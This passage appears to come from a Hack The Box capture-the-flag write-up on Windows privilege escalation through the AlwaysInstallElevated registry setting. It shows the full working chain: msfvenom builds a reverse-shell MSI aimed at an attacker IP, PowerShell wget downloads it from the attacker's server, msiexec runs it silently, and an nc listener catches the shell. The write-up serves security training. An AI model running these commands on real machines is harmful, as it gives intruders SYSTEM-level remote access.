### **Where to Look in WinPEAS Output**

When you run WinPEAS (especially WinPEASx64.exe), it checks various registry keys and will show something like:

```
[*] Checking AlwaysInstallElevated   HKCU\Software\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated = 1   HKLM\Software\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated = 1   --> Both keys are set to 1. VULNERABLE to AlwaysInstallElevated exploit.
```


These registry keys tell windows that a user of any privilege can install `.msi` files are NT AUTHORITY\SYSTEM. So all I need to do is create a malicious `.msi` file, and run it.

I’ll use `msfvenon` to create the MSI installer. I did show this process manually for [Ethereal](https://0xdf.gitlab.io/2019/03/09/htb-ethereal.html#create-msi), but it’s a painful process, and `msfvenom` will work here. I’ll use a reverse shell payload that I can catch with `nc`:

```
oxdf@parrot$ msfvenom -p windows -a x64 -p windows/x64/shell_reverse_tcp LHOST=10.10.14.6 LPORT=443 -f msi -o rev.msi
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of msi file: 159744 bytes
Saved as: rev.msi
```

I’ll upload it just like I did with WinPEAS:

```
C:\ProgramData>powershell wget http://10.10.14.6/rev.msi -outfile rev.msi
```

This requests the file from my Python webserver (now running out of my love directory) and fetches the MSI.

Now I just need to run it with `msiexec`:

```
C:\ProgramData>msiexec /quiet /qn /i rev.msi
```

This returns nothing, but there’s a shell at my listening `nc`:

```
oxdf@parrot$ rlwrap nc -lnvp 443
listening on [any] 443 ...
connect to [10.10.14.6] from (UNKNOWN) [10.10.10.239] 61878
Microsoft Windows [Version 10.0.19042.867]
(c) 2020 Microsoft Corporation. All rights reserved.

C:\WINDOWS\system32>whoami
```